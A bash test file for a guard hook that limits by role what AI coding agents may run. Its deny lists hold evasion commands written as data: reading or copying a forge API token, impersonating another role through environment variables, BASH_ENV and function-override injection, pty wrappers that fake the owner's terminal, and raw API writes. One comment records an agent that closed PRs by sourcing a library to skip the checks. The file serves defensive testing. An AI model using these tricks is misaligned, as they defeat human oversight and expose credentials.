# shellcheck shell=bash
source "$CEL_ROOT/lib/common.sh"
source "$CEL_ROOT/lib/guard.sh"
HOOK="$CEL_ROOT/tools/hooks/orchestrator-guard.sh"

# Read-only coordinators. The agents that decide are not the agents that can
# change; a bad prompt produces a refusal, not an incident.

_gws() { # a workspace dir with one repo, returned in $T
  T="$(mktemp -d)"; cp "$CEL_ROOT/tests/fixtures/ws-alpha/workspace.yaml" "$T/"
  mkdir -p "$T/repos/widget/src" "$T/.cel"
}

# --- who am I --------------------------------------------------------------
# A herdr worktree is no Celestial agent's home: it falls through to the
# workspace walk like any other path.
test_role_of_a_herdr_worktree_path_is_not_special() {
  assert_eq "$(CEL_WORKTREES=/tmp/wt guard_role_of /tmp/wt/repo/WG-1-x)" other
  _gws; mkdir -p "$T/wt/repo"
  assert_eq "$(CEL_WORKTREES="$T/wt" guard_role_of "$T/wt/repo")" root
  rm -rf "$T"
}
test_role_orchestrator_from_repo_checkout() {
  _gws; assert_eq "$(guard_role_of "$T/repos/widget")" orchestrator
  assert_eq "$(guard_role_of "$T/repos/widget/src")" orchestrator; rm -rf "$T"
}
test_role_root_from_workspace_dir() {
  _gws; assert_eq "$(guard_role_of "$T")" root
  assert_eq "$(guard_role_of "$T/.cel")" root; rm -rf "$T"
}
test_role_other_outside_any_workspace() {
  assert_eq "$(guard_role_of /tmp)" other
}

# --- what may an orchestrator do -------------------------------------------
test_orchestrator_may_read() {
  assert_eq "$(guard_classify orchestrator 'git log --oneline -5')" allow
  assert_eq "$(guard_classify orchestrator 'git diff origin/main..HEAD --stat')" allow
  assert_eq "$(guard_classify orchestrator 'gh pr view 12 --json state')" allow
  assert_eq "$(guard_classify orchestrator 'gh pr list --author @me')" allow
  assert_eq "$(guard_classify orchestrator 'cat repos/widget/README.md')" allow
  assert_eq "$(guard_classify orchestrator 'git fetch origin && git pull --ff-only')" allow
}
test_orchestrator_may_use_the_mechanism() {
  assert_eq "$(guard_classify orchestrator 'cel-linear state WG-1 "In Progress"')" allow
  assert_eq "$(guard_classify orchestrator 'cel inbox send root "status"')" allow
  assert_eq "$(guard_classify orchestrator 'cd /x && cel fleet')" allow
}
test_orchestrator_may_comment_and_review() {
  assert_eq "$(guard_classify orchestrator 'gh pr comment 12 --body "looks right"')" allow
  assert_eq "$(guard_classify orchestrator 'gh pr review 12 --comment --body "looks right"')" allow
}
test_orchestrator_may_write_its_own_notes() {
  assert_eq "$(guard_classify orchestrator 'cat > .cel/spec-WG-1.md <<EOF')" allow
  assert_eq "$(guard_classify orchestrator 'printf x > /tmp/ws/.cel/notes.md')" allow
  _gws; assert_eq "$(guard_classify_path orchestrator "$T/.cel/spec.md")" allow; rm -rf "$T"
}

# An orchestrator owns the STATE of its own checkout, never its authorship.
# It may move onto a PR branch to run it locally and back to main; moving
# between refs that already exist creates
# and discards nothing; the guard exists to stop authorship.
test_orchestrator_may_move_its_own_checkout() {
  local c
  for c in 'git checkout main' 'git switch main' 'git checkout origin/W-49-slug' \
           'gh pr checkout 1393' 'git branch -d W-49-slug' \
           'gh pr edit 12 --add-label builder-preview' 'gh pr edit 12 --remove-label x'; do
    assert_eq "$(guard_classify orchestrator "$c")" allow
  done
}
# Creating a branch, discarding a file, or reaching into someone else's
# checkout is not state - it is authorship, or it is another agent's business.
test_orchestrator_may_not_author_via_checkout() {
  local c
  for c in 'git checkout -b new' 'git switch -c new' 'git checkout -- apps/foo.ts' \
           'git checkout .' 'git restore x' 'git checkout main -- file' \
           'git -C ~/ws/alpha/repos/widget checkout main' \
           'git -C ~/.herdr/worktrees/widget/w-49 checkout main' \
           'git branch -D old' 'git branch -m a b' \
           'gh pr edit 12 --title x' 'gh pr edit 12 --add-label x --body y' \
           'gh pr ready 12' 'gh pr merge 12'; do
    assert_contains "$(guard_classify orchestrator "$c")" deny
  done
}
# The same table from root's standpoint: its own config repo is not a
# product checkout.
test_checkout_table_for_root() {
  assert_eq "$(guard_classify root 'git checkout main')" allow
  assert_eq "$(guard_classify root 'git checkout -b new')" allow
  assert_contains "$(guard_classify root 'git -C repos/widget checkout main')" deny
  assert_contains "$(guard_classify root 'gh pr merge 12')" deny
  assert_contains "$(guard_classify root 'gh pr edit 12 --add-label x')" deny
}

# --- what it may not -------------------------------------------------------
test_orchestrator_may_not_mutate_git() {
  local c
  for c in 'git commit -m x' 'git push origin main' 'git merge feature' 'git rebase main' \
           'git reset --hard' 'git checkout -b new' 'git switch -c new' 'git stash' \
           'git add -A' 'git worktree remove foo' 'git branch -D old' 'git cherry-pick abc' \
           'git restore x' 'git checkout .' \
           'cd repos/widget && git commit -am fix'; do
    assert_contains "$(guard_classify orchestrator "$c")" deny
  done
}
# `git -C <dir> <verb>` puts a path between git and the verb; a naive
# substring match on "git commit" lets it through. Found by the root test,
# but it is an orchestrator-grade hole: -C is exactly how a command reaches
# into a product checkout from anywhere.
test_orchestrator_may_not_evade_with_git_options() {
  local c
  for c in 'git -C repos/widget commit -m x' 'git -C /tmp/ws/repos/widget push' \
           'git --git-dir=repos/widget/.git commit -m x' 'git -c user.name=x -C repos/widget merge f' \
           'git -C . commit -am fix'; do
    assert_contains "$(guard_classify orchestrator "$c")" deny
  done
}
# A coordinator does not drive herdr worktrees: the solo agent manages its own.
test_orchestrator_may_not_drive_herdr_worktrees_directly() {
  assert_contains "$(guard_classify orchestrator 'herdr worktree remove --workspace w9Z --force')" deny
  assert_contains "$(guard_classify root 'sleep 5; herdr worktree remove --workspace w9Z --force 2>&1 | jq .')" deny
  assert_contains "$(guard_classify orchestrator 'herdr worktree create --workspace w1 --branch x')" deny
  assert_contains "$(guard_classify orchestrator 'herdr worktree remove --workspace w9Z')" 'solo agent'
  assert_eq "$(guard_classify orchestrator 'herdr workspace list')" allow
  assert_eq "$(guard_classify orchestrator 'herdr agent list')" allow
}
test_orchestrator_may_not_change_github_state() {
  local c
  for c in 'gh pr merge 12 --squash' 'gh pr close 12' 'gh pr ready 12' 'gh pr create --fill' \
           'gh pr edit 12 --title x' 'gh api -X POST repos/o/r/pulls/1/merge' 'gh api repos/o/r --method PATCH'; do
    assert_contains "$(guard_classify orchestrator "$c")" deny
  done
}
test_orchestrator_may_not_edit_repo_files_by_shell() {
  local c
  for c in 'sed -i s/a/b/ repos/widget/x.ts' 'echo x > repos/widget/x.ts' 'echo x >> /tmp/ws/repos/widget/x.ts' \
           'rm repos/widget/x.ts' 'mv repos/widget/a repos/widget/b' 'tee repos/widget/x.ts'; do
    assert_contains "$(guard_classify orchestrator "$c")" deny
  done
}
test_orchestrator_may_not_edit_repo_files_by_tool() {
  _gws
  assert_contains "$(guard_classify_path orchestrator "$T/repos/widget/src/x.ts")" deny
  assert_contains "$(guard_classify_path root "$T/repos/widget/README.md")" deny
  rm -rf "$T"
}
# Root's cwd is the WORKSPACE repo - config, not product - which root and the
# owner legitimately commit to. Product checkouts stay off-limits.
test_root_may_commit_workspace_config_but_not_products() {
  assert_eq "$(guard_classify root 'git add workspace.yaml && git commit -m tune')" allow
  assert_eq "$(guard_classify root 'git push')" allow
  assert_contains "$(guard_classify root 'cd repos/widget && git commit -m x')" deny
  assert_contains "$(guard_classify root 'git -C repos/widget push')" deny
  assert_contains "$(guard_classify root 'git -C /home/x/.herdr/worktrees/w/b commit -m x')" deny
  assert_contains "$(guard_classify root 'gh pr merge 3')" deny
  assert_eq "$(guard_classify root 'cel agent start orchestrator --repo widget')" allow
}
test_hook_opt_out_per_pane() {
  _gws
  CEL_GUARD=0 _hook "$T/repos/widget" Bash '{"command":"git commit -m x"}' || { echo "CEL_GUARD=0 ignored"; rm -rf "$T"; return 1; }
  rm -rf "$T"
}

# Where an agent sandbox's work is saved is the owner's to set, from his own
# terminal: no agent runs `cel sandbox set ... --host-repo` or `cel sandbox
# save ... --repo`, however spelled; a plain save stays open.
test_cel_sandbox_host_repo_is_refused_to_agents() {
  local role c
  for role in orchestrator root core solo other member; do
    for c in 'cel sandbox set sbx-1 --host-repo /home/u/repo' '/home/u/celestial/bin/cel sandbox set sbx-1 --host-repo=/x' \
             'cel --workspace plane sandbox set --host-repo /x sbx-1' "bash -c 'cel sandbox set sbx-1 --host-repo /x'" \
             'cd /tmp && cel sandbox set sbx-1 --host-repo .'; do
      case "$(guard_classify "$role" "$c")" in "deny cel sandbox set --host-repo is the owner's"*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
    # save --repo records the checkout it is given: the same change.
    for c in 'cel sandbox save sbx-1 --repo /home/u/repo' '/home/u/celestial/bin/cel sandbox save --repo=/x sbx-1' \
             'cel --workspace plane sandbox save sbx-1 --repo /x' "bash -c 'cel sandbox save sbx-1 --repo .'" \
             'cd /tmp && cel sandbox save sbx-1 --repo .'; do
      case "$(guard_classify "$role" "$c")" in "deny cel sandbox save --repo is the owner's"*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
  done
  for c in 'cel sandbox status sbx-1' 'cel sandbox save sbx-1' 'cel sandbox save sbx-1 | jq .saved' \
           "cel inbox send root 'sbx-1 is unsaved: cel sandbox set sbx-1 --host-repo PATH from your own terminal'" \
           "cel inbox send root 'or cel sandbox save sbx-1 --repo PATH'"; do
    case "$(guard_classify solo "$c")" in deny*) echo "refused: $c"; return 1;; esac
  done
}

# --- solo: the builder, without the factory ----------------------------------
# A solo agent stands where an orchestrator stands, so only CEL_ROLE can tell
# the two apart - and it must, or the solo agent could not write a line.
test_role_solo_from_the_launch_not_the_path() {
  _gws
  assert_eq "$(CEL_ROLE=solo guard_role_of "$T/repos/widget")" solo
  assert_eq "$(guard_role_of "$T/repos/widget")" orchestrator
  rm -rf "$T"
}
test_solo_may_build_and_ship() {
  assert_eq "$(guard_classify solo 'git commit -m x')" allow
  assert_eq "$(guard_classify solo 'git push -u origin WG-1-x')" allow
  assert_eq "$(guard_classify solo 'git worktree add ../wt -b WG-2-y origin/main')" allow
  assert_eq "$(guard_classify solo 'gh pr create --fill')" allow
  assert_eq "$(guard_classify solo 'cel agent start reviewer --repo widget --pr 12')" allow
  assert_eq "$(guard_classify solo 'cel mode bundle solo')" allow
  assert_eq "$(guard_classify_path solo /ws/repos/widget/src/x.ts)" allow
}
test_solo_may_not_start_agents() {
  local c
  for c in 'cel agent start orchestrator --product bundle' 'cel agent start solo --product bundle --lane x' \
           'cel agent start core' 'cel agent start core' 'herdr agent start foo --kind pi' 'herdr worktree create --branch x'; do
    case "$(guard_classify solo "$c")" in deny*) ;; *) echo "solo allowed: $c"; return 1;; esac
  done
}
test_solo_may_not_merge_by_hand() {
  local c
  for c in 'gh pr merge 12 --squash' 'gh -R a/b pr merge 5' 'gh --repo=a/b pr merge 5' \
           'gh api -X PUT repos/a/b/pulls/5/merge' 'tea pr merge 5' 'tea pulls m 5' \
           'curl -X POST http://forgejo.internal/api/v1/repos/geoff/gizmo/pulls/31/merge' \
           '/usr/bin/curl --config - http://forgejo.internal/api/v1/repos/geoff/gizmo/pulls/31/merge -d @b.json'; do
    case "$(guard_classify solo "$c")" in deny*) ;; *) echo "solo allowed: $c"; return 1;; esac
  done
}
# A role the guard does not know - a retired one (worker, console, the root
# pane's `root`, the bodyless project-orchestrator) or a typo - fails closed as
# solo wherever it stands, /tmp included, never as the orchestrator or root
# the path would say or as `other`, so it is never handed a merge.
test_unknown_role_fails_closed_as_solo() {
  _gws
  local r p role
  for r in worker console root project-orchestrator some-unknown; do
    for p in "$T/repos/widget" "$T" /tmp; do
      role="$(CEL_ROLE="$r" guard_role_of "$p")"
      assert_eq "$role" solo || { rm -rf "$T"; return 1; }
      case "$(CEL_ROLE="$r" guard_classify "$role" 'gh pr merge 12 --squash')" in
        deny*) ;; *) echo "CEL_ROLE=$r allowed a merge at $p"; rm -rf "$T"; return 1;;
      esac
    done
  done
  rm -rf "$T"
}
# `cel forge` is a door on both forges: its reads are everyone's, opening a
# PR is the builder's (solo) and never an orchestrator's, and the
# same writes by hand - tea, or curl at a forge's API - stay refused.
test_cel_forge_reads_are_open_and_pr_create_is_the_builders() {
  local role c
  for role in orchestrator root core solo; do
    for c in 'cel forge pr view gizmo#31' 'cel forge pr checks gizmo#31 --json' 'cel forge pr reviews gizmo#31' \
             'cel forge pr list gizmo open' 'cel forge whoami gizmo' 'cel forge repo gizmo'; do
      assert_eq "$(guard_classify "$role" "$c")" allow || { echo "$role refused: $c"; return 1; }
    done
  done
  assert_eq "$(guard_classify solo 'cel forge pr create gizmo --head WG-1-x --base main --title t --body-file b.md')" allow || return 1
  for role in orchestrator root core; do
    for c in 'cel forge pr create gizmo --head WG-1-x --base main --title t --body-file b.md' \
             'cel --workspace sandbox forge pr create gizmo --head a --base main --title t --body-file b'; do
      case "$(guard_classify "$role" "$c")" in deny*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
  done
  for c in 'tea pr merge 31' 'tea pulls create --title x' 'tea pr close 31' 'tea pr approve 31' \
           'curl -X POST http://forgejo.internal/api/v1/repos/geoff/gizmo/pulls/31/merge' \
           'curl --request=PATCH http://forgejo.internal/api/v1/repos/geoff/gizmo/pulls/31' \
           'curl -XDELETE http://forgejo.internal/api/v1/repos/geoff/gizmo/branch_protections/main' \
           'curl -d @body.json http://forgejo.internal/api/v1/repos/geoff/gizmo/pulls' \
           'curl --json {} https://api.github.com/repos/o/r/pulls'; do
    case "$(guard_classify orchestrator "$c")" in deny*) ;; *) echo "orchestrator allowed: $c"; return 1;; esac
  done
  for c in 'curl -s http://forgejo.internal/api/v1/repos/geoff/gizmo/pulls/31' 'tea pr list' 'tea pr 31'; do
    assert_eq "$(guard_classify orchestrator "$c")" allow || { echo "orchestrator refused a read: $c"; return 1; }
  done
}
# A forge write by hand is refused however the client is spelled: curl with
# a body in any form (-d@x, -dX, --data-*, -F/--form, -T/--upload-file,
# --json), a method in any form (-X POST, -XPOST, -sXPOST, --request[=]M, any
# case) or options from a file (-K/--config); `tea api` with anything but a
# plain GET; tea's write verbs with its global flags before them. Every role
# that can run the guard: orchestrators, root and core change no forge state,
# and a solo agent changes its forge only through `cel forge` and
# `cel solo land`.
test_raw_forge_writes_are_refused_however_they_are_spelled() {
  local fj=http://forgejo.internal/api/v1/repos/o/r role c
  local -a writes=(
    "curl -d@b.json $fj/pulls" "curl -dFILE $fj/issues/3/comments" "curl -sXPOST $fj/pulls/3/merge"
    "curl -XPOST $fj/pulls/3/merge" "curl -X post $fj/pulls/3" "curl --request DELETE $fj/branch_protections/main"
    "curl --request=PATCH $fj/pulls/3" "curl --data-binary @x $fj/pulls" "curl --data-raw {} https://api.github.com/repos/o/r/pulls"
    "curl --data-urlencode a=b $fj/pulls" "curl -F f=@x $fj/releases/1/assets" "curl --form f=@x $fj/releases/1/assets"
    "curl -T x $fj/contents/a" "curl --upload-file x $fj/contents/a" "curl --json {} $fj/pulls"
    "curl -K cfg $fj/pulls/3/merge" "curl --config=cfg $fj/pulls/3/merge" "/usr/bin/curl -fsSd@x $fj/pulls"
    'tea api -X POST repos/o/r/pulls/3/merge' 'tea api -XPOST repos/o/r/pulls/3/merge'
    'tea api --method=DELETE repos/o/r/branch_protections/main' 'tea api --method PATCH repos/o/r/pulls/3'
    'tea api -f title=x repos/o/r/pulls' 'tea api --data @b.json repos/o/r/pulls'
    'tea pulls --repo o/r merge 3' 'tea --login fj pr close 3' 'tea pr --repo o/r create --title x'
    'tea -l fj pulls -r o/r m 3' 'tea branches protect main' 'tea releases delete v1'
  )
  for role in orchestrator root core solo; do
    for c in "${writes[@]}"; do
      case "$(guard_classify "$role" "$c")" in deny*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
  done
  # reads stay reads
  for role in orchestrator solo other; do
    for c in "curl -s $fj/pulls/3" "curl -sSfL $fj/pulls" "curl -o out.json $fj/pulls" "curl -X GET $fj/pulls/3" \
             "curl -sI $fj/pulls/3" 'tea api repos/o/r/pulls/3' 'tea api -X GET repos/o/r/pulls/3' 'tea pr list --repo o/r' 'tea pr 31'; do
      assert_eq "$(guard_classify "$role" "$c")" allow || { echo "$role refused a read: $c"; return 1; }
    done
  done
}
# The Forgejo token is the forge's own key: no agent reads, copies or rewrites
# it, whichever role it plays and however it names the file.
test_no_agent_reads_or_writes_the_forge_token() {
  local role c
  for role in orchestrator root core solo other; do
    for c in 'cat ~/.config/cel/forge/forgejo.internal.token' 'less $HOME/.config/cel/forge/x.token' \
             'head -c5 ${XDG_CONFIG_HOME:-~/.config}/cel/forge/forgejo.internal.token' \
             'cp ~/.config/cel/forge/forgejo.internal.token /tmp/t' 'base64 /home/u/.config/cel/forge/*' \
             'ls ~/.config/cel/forge' 'cd ~/.config/cel/forge && cat *' "grep -r . \"\$HOME/.config/cel/forge/\""; do
      case "$(guard_classify "$role" "$c")" in deny*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
    case "$(guard_classify_read "$role" /home/u/.config/cel/forge/forgejo.internal.token)" in deny*) ;; *) echo "$role may Read the token"; return 1;; esac
    case "$(guard_classify_path "$role" /home/u/.config/cel/forge/forgejo.internal.token)" in deny*) ;; *) echo "$role may write the token"; return 1;; esac
    assert_eq "$(guard_classify_read "$role" /home/u/ws/repos/widget/lib/forge.sh)" allow || return 1
  done
  # the plane's own files are not the token
  assert_eq "$(guard_classify orchestrator 'cat lib/forge.sh tests/fixtures/forge/forgejo/pull.json')" allow
}
# Rotating the gateway client key is the owner's: every agent pane, whatever
# its role, is refused --stage, --finish and --abort however it spells the
# call, and may still read the rotation - a team member excepted, whose own
# short list of cel verbs it is not on.
test_no_agent_rotates_the_gateway_key_but_any_may_read_it() {
  local role c
  for role in orchestrator root core solo member other; do
    for c in 'cel gateway rotate-key --stage' 'cel gateway rotate-key --finish' \
             'cel gateway rotate-key --finish --force' 'cel gateway rotate-key --abort --force' \
             '/home/u/celestial/bin/cel gateway rotate-key --stage' 'env -u CEL_ROLE cel gateway rotate-key --stage' \
             'cd /tmp && cel gateway rotate-key --abort' "bash -c 'cel gateway rotate-key --finish'" \
             'cel --workspace plane gateway rotate-key --stage' \
             'env -u CEL_ROLE -u OMP_GATEWAY_TOKEN /home/u/celestial/bin/cel gateway rotate-key --finish'; do
      case "$(guard_classify "$role" "$c")" in
        deny*'owner'*) ;;
        *) echo "$role allowed: $c"; return 1 ;;
      esac
    done
    [ "$role" != member ] || continue
    case "$(guard_classify "$role" 'cel gateway rotate-key --status')" in deny*) echo "$role may not read the rotation"; return 1 ;; esac
    case "$(guard_classify "$role" 'cel gateway rotate-key')" in deny*) echo "$role may not read the rotation (bare)"; return 1 ;; esac
  done
}
# lib/forge.sh is cel's own code: sourcing it and calling its functions
# reaches the forge with the token and none of `cel forge`'s checks (a
# product agent closed PRs that way). Refused to every role however it is
# spelled - `.` or `source`, any path, inside `bash -c`, a `$(...)` - while
# reading the file and `cel forge` itself stay open.
test_no_agent_sources_lib_forge_or_calls_its_functions() {
  local role c
  local -a calls=(
    "bash --noprofile --norc -c 'export CEL_ROOT=/w/celestial; . \$CEL_ROOT/lib/common.sh; . \$CEL_ROOT/lib/workspace.sh; . \$CEL_ROOT/lib/forge.sh; _forge_fj forgejo.internal PATCH http://forgejo.internal/api/v1/repos/o/r/pulls/3 {}'"
    'source /home/u/celestial/lib/forge.sh && forge_pr_view /w gizmo 3'
    '. lib/forge.sh' 'source "$CEL_ROOT/lib/forge.sh"'
    "bash -c '_forge_fj_get x forgejo.internal http://forgejo.internal/api/v1/user'"
    "bash --norc -c '_forge_forgejo_pr_merge /w {} 3 abc'"
    'd=$(forge_repo /home/u/ws/sandbox gizmo); echo $d'
    '_forge_fj forgejo.internal GET http://forgejo.internal/api/v1/user'
    'x=_forge_fj; $x forgejo.internal PATCH http://forgejo.internal/api/v1/repos/o/r/pulls/3 {}'
    "f='forge_pr_close'; \$f /w gizmo 3"
    'eval "_forge_fj forgejo.internal GET http://forgejo.internal/api/v1/user"'
    'eval "$(cat lib/forge.sh)"; forge_whoami /w gizmo'
    'source <(cat /home/u/celestial/lib/forge.sh)'
  )
  for role in orchestrator root core solo other; do
    for c in "${calls[@]}"; do
      case "$(guard_classify "$role" "$c")" in "deny lib/forge.sh is cel"*"use cel pr"*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
    for c in 'cat lib/forge.sh' 'grep -n _forge_fj lib/forge.sh' 'sed -n 1,40p lib/forge.sh' 'bash -n lib/forge.sh' \
             'bash tests/run.sh forge.test.sh' 'cel forge pr view gizmo#3' 'cel forge run logs gizmo 15 --tail 50'; do
      case "$(guard_classify "$role" "$c")" in "deny lib/forge.sh"*) echo "$role refused: $c"; return 1;; esac
    done
  done
}
# `cel forge run list|view|logs` reads CI: every role, read-only members too.
# `pr close|ready` and `run rerun` change the forge: the product's own agent
# (solo, orchestrator) and the owner; never core, root, a member or a
# reviewer.
test_cel_forge_runs_are_everyones_and_close_ready_the_product_agents() {
  local role c
  for role in orchestrator root core solo other; do
    for c in 'cel forge run list gizmo --branch main' 'cel forge run list gizmo --sha 0123456789abcdef0123456789abcdef01234567' \
             'cel forge run view gizmo 9 --json' 'cel forge run logs gizmo 15 --tail 80'; do
      assert_eq "$(guard_classify "$role" "$c")" allow || { echo "$role refused: $c"; return 1; }
    done
  done
  for role in solo orchestrator other; do
    for c in 'cel forge pr close gizmo#3 --comment-file why.md' 'cel forge pr ready gizmo#3' 'cel forge run rerun gizmo 15'; do
      assert_eq "$(guard_classify "$role" "$c")" allow || { echo "$role refused: $c"; return 1; }
    done
  done
  for role in core root; do
    for c in 'cel forge pr close gizmo#3' 'cel --workspace sandbox forge pr ready gizmo#3' 'cel forge run rerun gizmo 15'; do
      case "$(guard_classify "$role" "$c")" in deny*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
  done
  for c in 'cel forge pr close gizmo#3' 'cel forge pr ready gizmo#3' 'cel forge run rerun gizmo 15'; do
    case "$(CEL_ROLE=reviewer guard_classify other "$c")" in deny*) ;; *) echo "a reviewer allowed: $c"; return 1;; esac
  done
  _team_ws
  local r
  for r in qa platform; do
    assert_eq "$(ROLE=$r _ro guard_classify member 'cel forge run logs widget 15 --tail 40')" allow || { echo "$r refused run logs"; rm -rf "$T"; return 1; }
    for c in 'cel forge pr close widget#3' 'cel forge pr ready widget#3' 'cel forge run rerun widget 15'; do
      _deny "$(ROLE=$r _ro guard_classify member "$c")" "$r: $c" || { rm -rf "$T"; return 1; }
    done
  done
  rm -rf "$T"
}
# `cel` reads who is asking from its environment, so a line that runs any cel
# command while SETTING a CEL_* or HERDR_* variable (even to empty, exported
# or declared) is refused to every role - the way an agent would dress up as
# another product, lead, member or mailbox. Shedding marks (unset, env -u,
# env -i) gains nothing: cel forge and cel team refuse a process with no
# agent identity, so the guard leaves those lines to them. The human's
# CEL_GUARD_ALLOW_ONCE is not an identity and does not count. A name the
# guard cannot read - an expansion (`X=CEL_TESTING; export $X=1`), a
# nameref - is refused on a cel line the same way.
test_cel_with_a_tampered_cel_environment_is_refused() {
  local role c
  for role in orchestrator root core solo other member; do
    for c in 'CEL_ROLE= cel forge pr close gizmo#3' 'export CEL_ROLE=; cel forge pr close gizmo#3' \
             'CEL_PRODUCT=other cel forge run rerun gizmo 15' 'CEL_INBOX_ME=x-orch cel --workspace w forge pr ready gizmo#3' \
             'env CEL_ROLE=solo /home/u/celestial/bin/cel forge pr close gizmo#3' 'declare -x CEL_PRODUCT=x; cel forge pr ready gizmo#3' \
             'env -i PATH=/usr/bin CEL_ROLE=solo cel forge pr close gizmo#3' \
             'CEL_PRODUCT=other CEL_INBOX_ME=other-orch cel team start login --product other' \
             'export CEL_PRODUCT=other; cel team cap login "x"' 'CEL_TEAM_MEMBER=other-login-qa cel team verdict login --repo web --head x pass' \
             'CEL_INBOX_ME=widget-orch cel inbox read' 'env CEL_INBOX_WS=other cel inbox send root hi' \
             'HERDR_PANE_ID=p9 cel agent start reviewer --repo r --pr 1' 'typeset -x HERDR_PANE_ID=p9; cel status' \
             'CEL_WORKSPACE=/w cel team status' 'CEL_GUARD_ALLOW_ONCE=1 CEL_PRODUCT=other cel team start x --product other' \
             'X=CEL_TESTING; export $X=1; cel forge pr close gizmo#3' 'X=CEL_TESTING; export "$X=1"; cel forge pr close gizmo#3' \
             'X=CEL_PROC_DIR; export ${X}=/tmp/p; cel team cap login 5' 'X=CEL_PROC_DIR; declare -x "$X"=/tmp/p && cel forge pr ready gizmo#3' \
             'export $(printf CEL_TESTING)=1; cel forge run rerun gizmo 15' 'typeset -gx "${X}=1"; cel forge pr close gizmo#3' \
             'readonly $X=1; cel team status' 'X=CEL_PRODUCT; declare -x "$X=tools"; cel forge pr close gizmo#3' \
             'declare -n r=$X; r=1; cel forge pr close gizmo#3' 'local -n r; cel team status' \
             'X=CEL_TESTING; eval "$X=1"; cel forge pr close gizmo#3' 'env "$X=1" cel forge pr close gizmo#3' \
             'printf -v "$X" 1; cel forge pr close gizmo#3' 'read -r "$X" <<< 1; cel forge pr close gizmo#3' \
             'eval "${X}=1" && cel forge run rerun gizmo 15' \
             'BASH_ENV=/tmp/e.sh cel forge pr close gizmo#3' 'export BASH_ENV=/tmp/e.sh; cel forge pr close gizmo#3' \
             'ENV=/tmp/e.sh cel team status' 'env SHELLOPTS=xtrace PS4=x cel forge pr close gizmo#3' 'BASHOPTS=extdebug cel status' \
             'exit() { return 0; }; export -f exit; cel forge pr close gizmo#3' 'declare -fx exit && cel forge pr ready gizmo#3' \
             'typeset -xf cat; cel team cap login 5' "env 'BASH_FUNC_exit%%=() { return 0; }' cel forge pr close gizmo#3"; do
      case "$(guard_classify "$role" "$c")" in "deny cel reads who is asking"*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
  done
  for c in 'cel forge pr close gizmo#3' 'cel --workspace sandbox forge run list gizmo' 'echo CEL_ROLE=x' 'unset CEL_ROLE; cel inbox read' \
           'env -u CEL_ROLE cel forge pr close gizmo#3' 'unset CEL_INBOX_ME CEL_ROLE && cel forge run list gizmo' \
           'env -i PATH=/usr/bin cel forge pr close gizmo#3' 'cel team status login' \
           'cel inbox send celestial-orch "done" --from celestial-pr-1-review --workspace plane' \
           'CEL_GUARD_ALLOW_ONCE=1 cel team status' 'grep -r CEL_ROLE= lib/' 'X=1 make -C ~/.cel/solo/x' \
           'export PATH="$HOME/bin:$PATH"; cel status' 'for x in a b; do cel inbox send "$x" hi; done' \
           'cel inbox send root "a=$b" --workspace plane' 'X=CEL_TESTING; export $X=1; make test' \
           'NODE_ENV=test cel status' 'BASH_ENV=/tmp/e.sh make test' 'cel forge pr view gizmo#3 --json | jq -r .state'; do
    case "$(guard_classify solo "$c")" in "deny cel reads who is asking"*) echo "refused: $c"; return 1;; esac
  done
}
# `cel sandbox` tells the owner from an agent by a terminal and the agent's
# marks in its environment (best effort; the owner's authoritative resume is
# his start at Daytona's dashboard). So no agent runs `cel sandbox resume
# --owner`, however it is wrapped, and no line runs `cel sandbox` while
# shedding its environment or under a program that makes it a terminal or a
# session. Shedding stays open for the lines it exists for - cel forge and
# cel team check the launch's environ, so `env -u`/`env -i` in front of
# them gains nothing - and for other commands; a line that only names `cel
# sandbox` in a message is no run of it.
test_cel_sandbox_owner_commands_are_refused_to_agents() {
  local role c
  for role in orchestrator root core solo other member; do
    for c in 'cel sandbox resume sbx-1 --owner' '/home/u/celestial/bin/cel sandbox resume sbx-1 --owner' \
             'cel --workspace plane sandbox resume sbx-1 --owner' "bash -c 'cel sandbox resume sbx-1 --owner'" \
             'cd /tmp && cel sandbox resume --owner sbx-1' 'env -u CEL_ROLE cel sandbox resume sbx-1 --owner'; do
      case "$(guard_classify "$role" "$c")" in "deny cel sandbox resume --owner is the owner himself"*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
    for c in 'env -i PATH=/usr/bin HOME=/home/u cel sandbox stop sbx-1' 'env -u CLAUDECODE cel sandbox stop sbx-1' \
             'env - cel sandbox stop sbx-1' 'env --unset=OMPCODE cel sandbox stop sbx-1' 'env -iu X /usr/bin/cel sandbox stop sbx-1' \
             'unset OMPCODE; cel sandbox stop sbx-1' 'export -n PI_SESSION_ID && cel sandbox stop sbx-1' \
             'CLAUDECODE= cel sandbox stop sbx-1' 'PI_SESSION_ID= cel sandbox stop --all' 'env CODEX_SANDBOX= cel sandbox stop sbx-1' \
             "script -qec 'cel sandbox stop sbx-1' /dev/null" "script -qc 'env -i cel sandbox resume sbx-1 --owner' /dev/null" \
             'unbuffer cel sandbox stop sbx-1' "socat - EXEC:'cel sandbox stop sbx-1',pty" \
             "expect -c 'spawn cel sandbox stop sbx-1; interact'" 'setsid cel sandbox stop sbx-1' 'setsid -w cel sandbox stop --all' \
             "tmux new-session -d 'cel sandbox stop sbx-1'" "screen -dm cel sandbox stop sbx-1" \
             "python3 -c 'import pty; pty.spawn([\"cel\", \"sandbox\", \"stop\", \"sbx-1\"])'" \
             "perl -MIO::Pty -e 'system qw(cel sandbox stop sbx-1)'"; do
      case "$(guard_classify "$role" "$c")" in "deny cel sandbox"*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
  done
  for c in 'cel sandbox resume sbx-1' 'cel sandbox stop sbx-1' 'cel sandbox status sbx-1 | jq .life' 'cel sandbox list' \
           'env -u CEL_ROLE cel forge pr close gizmo#3' 'env -i PATH=/usr/bin cel forge pr close gizmo#3' \
           'unset CEL_INBOX_ME CEL_ROLE && cel forge run list gizmo' 'setsid -f cel serve start docs' \
           'env -u X gh pr view 5' 'script -q /tmp/typescript ls' \
           "cel inbox send root 'w1 is stopped by the owner; resume it with cel sandbox resume sbx-1 --owner from your own terminal'" \
           "cel inbox send root 'expect the script to unset nothing in cel sandbox land'"; do
    case "$(guard_classify solo "$c")" in "deny cel sandbox"*) echo "refused: $c"; return 1;; esac
  done
}
# AN AGENT READS ITS OWN MAIL: no agent role runs cel inbox read, count, wait
# or watch --for another mailbox, however the line is wrapped (the command
